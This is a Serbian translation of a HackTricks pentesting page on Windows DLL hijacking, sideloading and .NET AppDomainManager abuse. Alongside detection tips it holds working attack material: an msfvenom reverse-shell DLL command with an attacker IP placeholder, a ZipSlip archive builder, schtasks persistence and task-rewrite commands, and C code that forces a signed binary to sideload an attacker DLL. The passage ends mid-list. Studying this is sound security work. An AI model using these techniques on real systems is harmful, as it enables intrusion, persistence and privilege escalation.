# <span class="translation-source-anchor" id="dll-hijacking"></span>Otmica DLL-a

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Osnovne informacije

Otmica DLL-a podrazumeva manipulisanje pouzdanom aplikacijom kako bi učitala zlonamerni DLL. Ovaj izraz obuhvata nekoliko taktika, poput **lažiranja DLL-a, ubacivanja i bočnog učitavanja**. Uglavnom se koristi za izvršavanje koda i postizanje postojanosti, a ređe za eskalaciju privilegija. Iako je ovde naglasak na eskalaciji, način otmice ostaje isti bez obzira na cilj.

### <span class="translation-source-anchor" id="common-techniques"></span>Uobičajene tehnike

Za otmicu DLL-a koristi se nekoliko metoda, a njihova efikasnost zavisi od strategije koju aplikacija koristi za učitavanje DLL-ova:<sup>[[4]](#references)</sup>

1. **Zamena DLL-a**: Zamena originalnog DLL-a zlonamernim, uz mogućnost korišćenja posredovanja DLL-a kako bi se sačuvala funkcionalnost originalnog DLL-a.
2. **Otmica redosleda pretrage DLL-ova**: Postavljanje zlonamernog DLL-a u putanju pretrage ispred legitimnog DLL-a, čime se iskorišćava obrazac pretrage aplikacije.
3. **Otmica nepostojećeg DLL-a**: Kreiranje zlonamernog DLL-a koji će aplikacija učitati, misleći da je reč o nepostojećem DLL-u koji joj je potreban.
4. **Preusmeravanje DLL-a**: Izmena parametara pretrage kao što su `%PATH%` ili datoteke `.exe.manifest` / `.exe.local` kako bi se aplikacija usmerila na zlonamerni DLL.
5. **Zamena DLL-a u WinSxS-u**: Zamena legitimnog DLL-a zlonamernim ekvivalentom u direktorijumu WinSxS; ova metoda se često povezuje s bočnim učitavanjem DLL-a.
6. **Otmica DLL-a relativnom putanjom**: Postavljanje zlonamernog DLL-a u direktorijum pod kontrolom korisnika, zajedno s kopiranom aplikacijom; slično tehnikama izvršavanja preko binarnog posrednika.

Aplikacija može da koristi i **sopstveni učitavač DLL-ova**. Proces s povišenim privilegijama može da izlista poddirektorijum, poput `Libraries` ili `Plugins`, i prosledi izabrani DLL pomoćnom procesu, nezavisno od uobičajenog redosleda pretrage DLL-ova u operativnom sistemu Windows. Ako drugi nalog može da kreira datoteke baš u tom direktorijumu, tretirajte to kao trag za dalju proveru: utvrdite identitet procesa, efektivne ACL dozvole direktorijuma, pravilo za izbor datoteke i da li je moguće pokrenuti operaciju učitavanja. To što je direktorijum pored izvršne datoteke moguće menjati ne dokazuje da proces iz njega učitava DLL-ove.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Naknadno dodavanje uvoza u PE datoteku

Kod klasičnog bočnog učitavanja pouzdana PE datoteka ostaje neizmenjena, a napadač preuzima razrešavanje imena DLL-a. **Dodavanje uvoza** , nasuprot tome, menja PE datoteku koju je pouzdani program već učitao. Napadač dodaje deskriptor uvoza i povezane stavke za pretragu/IAT za DLL koji kontroliše. Kada Windows rekurzivno razreši tu zavisnost, učitava dodati DLL i pokreće njegov inicijalizacioni kod unutar procesa koji je inače legitiman. Ovo je izmena PE datoteke na disku, a ne ista operacija kao zamena pokazivača na funkciju u aktivnom IAT-u tokom izvršavanja, pomoću kuke.<sup>[[31]](#references)[[32]](#references)</sup>

Izmenjena PE datoteka može biti posredni DLL dobavljača, a ne izvršna datoteka koju pokreće korisnik ili Planer zadataka. Lanac koji se može ponovo upotrebiti izgleda ovako:<sup>[[32]](#references)</sup>

1. Kopirajte legitimnu izvršnu datoteku i njene zavisnosti u direktorijum pod kontrolom napadača.
2. Izmenite uvoznu strukturu jedne zavisnosti tako da upućuje na zlonamerni DLL, uz očuvanje očekivanih izvoza i uobičajenog ponašanja te zavisnosti.
3. Podesite automatsko pokretanje ili zakazani zadatak da pokrene legitimnu izvršnu datoteku. Učitavač mapira izmenjenu zavisnost, a zatim i novouvezeni DLL. Pogledajte [Podizanje privilegija pomoću automatskog pokretanja](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) za nabrajanje zadataka.
4. Izbegavajte zahtevnu obradu u funkciji `DllMain`; uočeni učitavač je kreirao radnu nit i tamo nastavio dešifrovanje u fazama.

Ovo se razlikuje od kompromitovanja lanca snabdevanja na strani dobavljača: paket dobavljača je čist, a izmena uvoza se obavlja nakon instalacije. Pregledajte sve module u direktorijumu za pripremu, a ne samo EXE datoteku domaćina: uporedite spiskove uvoza zavisnosti i heševe sa poznatom ispravnom instalacijom, proverite potpise i istražite binarne datoteke dobavljača pokrenute sa neočekivanih lokacija sa dozvolom upisa, kao što je `C:\ProgramData`. Zakazani zadatak koji upućuje na kopirani izveštavač o padu ili program za ažuriranje u takvom direktorijumu naročito je koristan trag za dalju istragu.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>Otmica AppDomainManager-a (`<exe>.config` + sklop napadača)

Klasično bočno učitavanje DLL-a nije jedini način da se pouzdan proces **.NET Framework** navede da učita napadačev kod. Ako je ciljana izvršna datoteka **upravljana** aplikacija, CLR takođe proverava **konfiguracionu datoteku aplikacije** čiji naziv odgovara nazivu izvršne datoteke (na primer, `Setup.exe.config`). Ta datoteka može da definiše prilagođeni **AppDomainManager**. Ako konfiguracija upućuje na sklop pod kontrolom napadača, smešten pored EXE datoteke, CLR ga učitava **pre uobičajenog puta izvršavanja aplikacije** i pokreće unutar pouzdanog procesa.<sup>[[24]](#references)</sup>

Prema Microsoftovoj šemi konfiguracije za .NET Framework, oba elementa `<appDomainManagerAssembly>` i `<appDomainManagerType>` moraju biti prisutna da bi se koristio prilagođeni menadžer.<sup>[[16]](#references)[[17]](#references)</sup>

Minimalna konfiguracija:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Minimalni menadžer:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Praktične napomene:
- Ova tehnika je specifična za **.NET Framework** . Zasniva se na tumačenju CLR konfiguracije, a ne na redosledu pretrage Win32 DLL-ova.
- Domaćin zaista mora biti **upravljana EXE datoteka**. Brza provera: `sigcheck -m target.exe`, `corflags target.exe` ili potražite **zaglavlje CLR okruženja za izvršavanje** u PE metapodacima.
- Naziv konfiguracione datoteke mora tačno da odgovara nazivu izvršne datoteke (`<binary>.config`); obično se nalazi **pored EXE datoteke**.
- Ovo je korisno uz **potpisane Microsoftove/binarne datoteke dobavljača** , jer pouzdana EXE datoteka ostaje netaknuta, dok se zlonamerni upravljani sklop izvršava unutar procesa.
- Ako već imate direktorijum instalacionog programa ili programa za ažuriranje u koji može da se upisuje, otmica AppDomainManager-a može da posluži kao **prva faza**, a zatim slede klasično bočno učitavanje DLL-a ili reflektivno učitavanje u kasnijim fazama.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Potpisani tip AppDomainManager-a kao element konfiguracione datoteke

Uobičajena otmica AppDomainManager-a pomoću konfiguracije, opisana iznad, upućuje na sklop napadača. Drugi način u .NET Framework-u koristi **potpisani sklop**, pripremljen pored domaćina ili dostupan na drugi način, čiji tip menadžera čita podatke iz pratećih datoteka pod kontrolom napadača. Napadač i dalje mora da kontroliše susednu datoteku `.exe.config` upravljanog domaćina i sekundarne datoteke; potpis izabranog sklopa ne čini njegove konfiguracione ulaze bezbednim. Mehanizam konfiguracije predstavlja ustaljeno ponašanje AppDomainManager-a, dok je povezivanje preko potpisanog tipa opisano u nastavku uočeno tokom analize NetamLoader-a.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

У том ланцу конфигурација бира `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` из `Microsoft.HostIntegration.Connectors`. Током иницијализације тражи `fabric.config` у директоријуму апликације. Ставка `customType` наводи `System.Resources.ResXResourceSet` и прослеђује `Resources.resx` као аргумент конструктора, чиме се долази до парсера ресурса без испоруке DLL-а менаџера направљеног од стране нападача. То захтева да се потписани склоп повезан са AppFabric-ом и наведене класе платформе разрешавају на циљном систему; то није универзално својство сваког управљаног EXE-а.<sup>[[35]](#references)</sup> Конфигурисани AppDomainManager такође захтева апликацију са пуним поверењем; у супротном CLR баца `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Садржај датотеке `Resources.resx` представља место десеријализације, а не само датотеку са подацима; погледајте [RESX у BinaryFormatter и XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). У пријављеној фази, XAML учитавач је такође извео AES кључ из SHA-256 хеша **целе командне линије хоста претворене у мала слова** и употребио првих 16 бајтова декодираног блока као IV. Зато поновна репродукција датотека са другом командном линијом не успева при дешифровању, пре учитавања следећег XAML-а.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager као преузимач и покретач заказаног задатка

Практичан образац упада је упаривање поузданог управљаног EXE-а и злонамерне датотеке `*.config` и злонамерног DLL-а AppDomainManager-а који служи само као **мали покретач**:<sup>[[25]](#references)</sup>

1. Корисник покреће потписани .NET инсталатер или програм за ажурирање са уверљиве локације, попут `%USERPROFILE%\Downloads`.
2. Пратећа конфигурациона датотека наводи CLR да учита склоп нападача **пре** него што започне логика легитимне апликације.
3. Злонамерни менаџер проверава **путању** (на пример, наставља само ако се хост EXE покреће из фасцикле `Downloads`, а другу фазу покреће само из фасцикле `%LOCALAPPDATA%`).
4. Ако провера прође, преузима стварни терет у путању у коју корисник може да уписује, као што је `%LOCALAPPDATA%\PerfWatson2.exe`, и успоставља постојаност помоћу заказаног задатка.

Зашто је ова варијанта важна:
- Потписани хост EXE остаје непромењен, па анализа која проверава само хеш главне бинарне датотеке може да пропусти компромитовање.
- Једноставна **антианализа заснована на путањи** је честа: премештање ZIP/EXE/DLL тријаде на радну површину, у Temp или на путању сандбокса може намерно да прекине ланац.
- DLL AppDomainManager-а у првој фази може да остане сићушан и ненаметљив, док се стварни имплант преузима касније.

Пример минималног успостављања постојаности који се често виђа уз овај образац:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes:
- ` /rl highest` значи **највиши доступни ниво** за тог корисника/сесију; само по себи не гарантује ескалацију до SYSTEM-а.
- Ову технику је често боље сврстати у **извршавање/успостављање постојаности злоупотребом .NET конфигурације** него у класично отимање редоследа претраге због недостајућег DLL-а, иако оператори често комбинују оба приступа.

Показатељи за откривање:
- Потписани .NET извршни фајлови покренути из **путања за распакивање ZIP датотека**, фасцикле `Downloads`, фасцикле `%TEMP%` или других фасцикли у које корисник може да уписује, са **пратећом** `<exe>.config`.
- Novi zakazani zadaci čija radnja upućuje na `%LOCALAPPDATA%`, `%APPDATA%` ili `Downloads` i čiji nazivi oponašaju programe za ažuriranje pregledača/proizvođača.
- Kratkotrajni upravljani procesi za pokretanje koji odmah preuzimaju drugi EXE, a zatim pokreću `schtasks.exe`.
- Uzorci koji se rano prekidaju ako putanja izvršne datoteke ne odgovara očekivanom direktorijumu korisničkog profila.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Otmica postojećeg zakazanog zadatka radi ponovnog pokretanja lanca bočnog učitavanja

Za održavanje pristupa nemojte tražiti samo **kreiranje novog zadatka**. Neke grupe napadača čekaju da legitimni instalacioni program kreira **uobičajeni zadatak za ažuriranje** , a zatim **prepravljaju radnju zadatka** tako da postojeći naziv, autor i okidač i dalje deluju poznato braniocima.

Ponovljiv postupak:
1. Instalirajte/pokrenite legitimni softver i utvrdite koji zadatak obično kreira.
2. Izvezite XML zadatka i zabeležite trenutne vrednosti `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Zamenite samo radnju tako da zadatak pokreće vaš **pouzdani EXE domaćin** iz direktorijuma za privremeno skladištenje u koji korisnik može da upisuje, a koji zatim bočno učitava ili učitava putem AppDomain-a stvarni korisni teret.
4. Ponovo registrujte zadatak pod istim nazivom umesto da kreirate novi, upadljiv artefakt za održavanje pristupa.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Zašto je teže uočljiv:
- Naziv zadatka i dalje može delovati legitimno (na primer, zadatak za ažuriranje proizvođača).
- Pokreće ga **usluga Task Scheduler** , pa provera nadređenog procesa/pretka često vidi očekivani lanac zakazivanja umesto `explorer.exe`.
- Timovi za DFIR koji traže samo **nove nazive zadataka** mogu propustiti zadatak čija je registracija već postojala, ali čija radnja sada upućuje na `%LOCALAPPDATA%`, `%APPDATA%` ili drugu putanju pod kontrolom napadača.

Brze smernice za istragu:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Uporedite XML datoteke `C:\Windows\System32\Tasks\*` i metapodatke `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` sa referentnim stanjem.
- Generišite upozorenje kada se **zadatak za ažuriranje koji izgleda kao da pripada proizvođaču** izvršava iz **direktorijuma u koje korisnik može da upisuje** ili pokreće .NET EXE uz pridruženu datoteku `*.config`.

> [!TIP]
> Za detaljan opis lanca koji kombinuje HTML privremeno skladištenje, AES-CTR konfiguracije i .NET implantate sa bočnim učitavanjem DLL-ova, pogledajte postupak u nastavku.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Povezivanje faze bočnog učitavanja sa komandnom linijom usluge

Bočno učitani DLL može zahtevati više od očekivanih naziva EXE datoteke domaćina i DLL-a. Mandiant je opisao učitavač koji vezuje dešifrovanje korisnog tereta za аргумент командне линије и назив извршне датотеке домаћина.<sup>[[33]](#references)</sup> У каснијем ланцу подржаном услугом, копирани легитимни домаћин учитао је суседни `mscoree.dll`, који је извозио `LockClrVersion` и дешифровао уграђену фазу тек након извођења AES-128 кључа из аргумента услуге и основног назива извршне датотеке домаћина. Сваки улаз је скраћен или допуњен нултим бајтовима до 16 бајтова; кључ добијен операцијом над бајтовима био је `argument XOR embedded_key XOR executable_basename`, а затим је корисни терет дешифрован помоћу AES-CBC без допуњавања. Преименовање домаћина или његово покретање без очекиваног аргумента мења кључ и спречава дешифровање ове фазе, чак и ако се DLL и даље учитава. Sačuvajte tačan argument komandne linije i osnovno ime prilikom reprodukovanja ili analiziranja ove varijante.<sup>[[34]](#references)</sup>

Ovo je **kapija za payload postavljena na uobičajeno bočno učitavanje DLL-a**, a ne novo pravilo redosleda pretrage DLL-ova niti samostalni primitiv za eskalaciju privilegija. Bezbednosni kontekst servisa određuje nivo privilegija koji se dobija. [GitHub tok rada za C2 preko problema/datoteke](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) zasebno dokumentuje kasniji transport.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Pronalaženje DLL-ova koji nedostaju

Najčešći način da pronađete DLL-ove koji nedostaju u sistemu jeste da pokrenete [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) iz paketa Sysinternals i **podesite** **sledeća 2 filtera**:

![Uobičajene tehnike – Pronalaženje DLL-ova koji nedostaju: Najčešći način da pronađete DLL-ove koji nedostaju u sistemu jeste da pokrenete procmon iz paketa Sysinternals i podesite sledeća 2 filtera](<../../../images/image (961).png>)

![Uobičajene tehnike – Pronalaženje DLL-ova koji nedostaju: Najčešći način da pronađete DLL-ove koji nedostaju u sistemu jeste da pokrenete procmon iz paketa Sysinternals i podesite sledeća 2 filtera](<../../../images/image (230).png>)

i prikažete samo **aktivnost sistema datoteka**:

![Uobičajene tehnike – Pronalaženje DLL-ova koji nedostaju: i prikažete samo aktivnost sistema datoteka](<../../../images/image (153).png>)

Ako tražite **DLL-ove koji generalno nedostaju** , ostavite ovo **pokrenuto** nekoliko **sekundi**.\
Ako tražite **DLL koji nedostaje u određenoj izvršnoj datoteci**, dodajte još jedan filter, na primer **„Process Name“ „contains“ `<exec name>`**, izvršite je i zaustavite snimanje događaja.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Iskorišćavanje DLL-ova koji nedostaju

Da biste eskalirali privilegije, potražite **DLL koji privilegovani proces pokušava da učita** sa lokacije u koju možete da upisujete. To se može dogoditi kada imate kontrolu nad direktorijumom koji se pretražuje pre direktorijuma u kom se nalazi legitimni DLL ili kada traženi DLL ne postoji, a možete da upisujete u neki od direktorijuma koji se pretražuju.

### <span class="translation-source-anchor" id="dll-search-order"></span>Redosled pretrage DLL-ova

**U** [**Microsoft dokumentaciji**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **možete pronaći konkretan opis načina učitavanja DLL-ova.**

**Windows aplikacije** traže DLL-ove prateći skup **unapred definisanih putanja za pretragu**, određenim redosledom. Do otmice DLL-a dolazi kada se zlonamerni DLL strateški smesti u jedan od ovih direktorijuma, čime se obezbeđuje da bude učitan pre autentičnog DLL-a. Da biste to sprečili, obezbedite da aplikacija koristi apsolutne putanje kada navodi DLL-ove koji su joj potrebni.

U nastavku možete videti **redosled pretrage DLL-ova na 32-bitnim** sistemima:

1. Direktorijum iz kog je aplikacija učitana.
2. Sistemski direktorijum. Koristite funkciju [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) da biste dobili putanju do ovog direktorijuma.(_C:\Windows\System32_)
3. 16-bitni sistemski direktorijum. Ne postoji funkcija za dobijanje putanje do ovog direktorijuma, ali se on pretražuje. (_C:\Windows\System_)
4. Windows direktorijum. Koristite funkciju [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) da biste dobili putanju do ovog direktorijuma.
   1. (_C:\Windows_)
5. Тренутни директоријум.
6. Директоријуми наведени у променљивој окружења PATH. Имајте у виду да ово не обухвата путању за појединачне апликације наведену у кључу регистра **App Paths** . Кључ **App Paths** се не користи при израчунавању путање за претрагу DLL-ова.

То је **подразумевани** редослед претраге када је омогућен **SafeDllSearchMode** . Када је онемогућен, тренутни директоријум се помера на друго место. Да бисте онемогућили ову функцију, направите вредност регистра **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** и поставите је на 0 (подразумевано је омогућена).

Ако се функција [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) позове са **LOAD_WITH_ALTERED_SEARCH_PATH** , претрага почиње у директоријуму извршног модула који **LoadLibraryEx** учитава.

Најзад, DLL може да се учита навођењем апсолутне путање, а не имена. У том случају Windows тражи сам DLL само на тој путањи; зависности које се захтевају по имену и даље прате важећи редослед претраге.

Постоје и други начини за измену редоследа претраге, али их овде нећу објашњавати.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Комбиновање произвољног уписа датотеке са отмицом недостајућег DLL-а

**Повезана техника:** [пребацивање тачке монтирања уз помоћ oplock-а ради ометања привилегованог отклањања проблема](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Користите филтере у **ProcMon** (`Process Name` = циљни EXE, `Path` се завршава са `.dll`, `Result` = `NAME NOT FOUND`) да бисте прикупили имена DLL-ова које процес тражи, али не може да пронађе.<sup>[[14]](#references)</sup>
2. Ако се бинарни програм покреће по **распореду/као услуга**, смештање DLL-а са једним од тих имена у **директоријум апликације** (ставка бр. 1 у редоследу претраге) довешће до његовог учитавања при следећем покретању. У једном случају са .NET скенером, процес је тражио `hostfxr.dll` у `C:\samples\app\` пре него што је учитао праву копију из `C:\Program Files\dotnet\fxr\...`.
3. Направите DLL са корисним теретом (нпр. обрнутом љуском) и било којим извозом: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Ако је ваш примитив **произвољни упис у стилу ZipSlip**, направите ZIP чија ставка излази из директоријума за распакивање, тако да DLL заврши у фасцикли апликације:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Поставите архиву у надгледано пријемно сандуче/дељену фасциклу; када заказани задатак поново покрене процес, он ће учитати злонамерни DLL и извршити ваш код као налог услуге.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Постављање вођено конфигурацијом у директоријум за бочно учитавање DLL-а

Конфигурација **ресурса** преузета са удаљеног сервера, а не само манифест ажурирања извршног програма, може одредити где клијент чува преузете датотеке. У погођеним издањима Windows верзије Sogou Input Method пре верзије 16.10, команда `SGTool.exe --appid=scdreg -update` је преко HTTP-а преузимала конфигурацију икона брендираног речника. Одговор је користио AES-256-CBC са кључем и вектором иницијализације уграђеним у `SGTool.exe`, па шифровање није потврђивало идентитет сервера. Нападач који контролише DNS разрешавање или HTTP одговор могао је да достави измењену шифровану конфигурацију. URL-ови за преузимање, одговарајуће вредности `md5` и одредишна поља `icon` могли су да се измене заједно; контролна сума је потврђивала датотеке које је одабрао нападач, а не њихово порекло од добављача.<sup>[[36]](#references)</sup>

Пратите **поље конфигурације → сачувана датотека → окидач извршавања**. У овом случају, фалсификовани уноси икона сачували су потписани извршни програм као `\SogouInput\Components\SogouComMgr.exe`, а DLL као `\SogouInput\Components\libcef.dll`. Kasnija instalacija ili učitavanje komponente pokrenuli su zamenjeni menadžer, koji je učitao susedni DLL. Alternativno, legitimni menadžer mogao je da pokrene pripremljeni pomoćni izvršni program iz direktorijuma sa oznakom verzije `\Components\biz_center\<version_number>\` prilikom obrade `-invoke BizCenterComBundle BizCenterCom`; pomoćni program je zatim učitao susedni DLL bočnim učitavanjem. Ovi načini ne mogu se koristiti istovremeno: prvim se zamenjuje menadžer potreban za drugi. Oba mogu da poremete rad aplikacije, a nova verzija komponente može da zaobiđe pripremljeni direktorijum sa oznakom verzije. Izvršavanje se odvija u kontekstu komponente i ne podrazumeva povišene privilegije. Za povezanu granicu metapodataka/kontrolne sume bez autentifikacije, pogledajte [otmicu automatskog ažuriranja](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Prisilno bočno učitavanje pomoću RTL_USER_PROCESS_PARAMETERS.DllPath

Napredan način da se deterministički utiče na putanju pretrage DLL-ova novokreiranog procesa jeste da se postavi polje DllPath u RTL_USER_PROCESS_PARAMETERS prilikom kreiranja procesa pomoću izvornih API-ja ntdll-a. Navođenjem direktorijuma kojim upravlja napadač ovde, može se naterati ciljni proces koji razrešava uvezeni DLL po imenu (bez apsolutne putanje i bez korišćenja bezbednih zastavica za učitavanje) da učita zlonamerni DLL iz tog direktorijuma.

Ključna ideja
- Napravite parametre procesa pomoću RtlCreateProcessParametersEx i navedite prilagođeni DllPath koji upućuje na fasciklu pod vašom kontrolom (npr. direktorijum u kojem se nalazi vaš dropper/unpacker).
- Kreirajte proces pomoću RtlCreateUserProcess. Kada ciljna binarna datoteka razrešava DLL po imenu, učitavač će tokom razrešavanja proveriti ovaj navedeni DllPath, čime se omogućava pouzdano bočno učitavanje čak i kada se zlonamerni DLL ne nalazi u istom direktorijumu kao ciljni EXE.

Notes/limitations
- Ovo utiče na podređeni proces koji se kreira; razlikuje se od SetDllDirectory, koji utiče samo na trenutni proces.
- Cilj mora da uveze DLL ili da pozove LoadLibrary za DLL po imenu (bez apsolutne putanje i bez korišćenja LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- KnownDLL-ovi i tvrdo kodirane apsolutne putanje ne mogu se oteti. Izvezeni prosleđeni simboli i SxS mogu da promene redosled prioriteta.

Minimalni primer u C-u (ntdll, široki nizovi znakova, pojednostavljena obrada grešaka):

<details>
<summary>Potpun primer u C-u: prisilno bočno učitavanje DLL-a pomoću RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Primer operativne upotrebe
- Postavite zlonamerni xmllite.dll (koji izvozi potrebne funkcije ili ih prosleđuje stvarnom DLL-u) u direktorijum DllPath.
- Pokrenite potpisanu binarnu datoteku za koju se zna da po imenu traži xmllite.dll, koristeći gornju tehniku. Učitavač razrešava uvoz pomoću navedenog DllPath i bočno učitava vaš DLL.

Primećeno je da se ova tehnika koristi u stvarnim napadima za pokretanje višefaznih lanaca bočnog učitavanja: početni pokretač ispušta pomoćni DLL, koji zatim pokreće binarnu datoteku potpisanu od strane Microsofta, podložnu otmici, sa prilagođenim DllPath-om da bi se prisililo učitavanje DLL-a napadača iz privremenog direktorijuma.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Otimaње .NET AppDomainManager-a pomoću `.exe.config`

Za ciljeve **.NET Framework** , bočno učitavanje može da se obavi **pre `Main()`** bez menjanja memorije, zloupotrebom susedne datoteke **`.exe.config`** aplikacije. Umesto da se oslanja samo na redosled pretrage Win32 DLL-ova, napadač postavlja legitimni .NET EXE pored zlonamerne konfiguracije i jednog ili više sklopova pod kontrolom napadača.

Kako lanac funkcioniše:<sup>[[15]](#references)[[22]](#references)</sup>
1. Host EXE se pokreće, a **CLR učitava `<exe>.config`**.
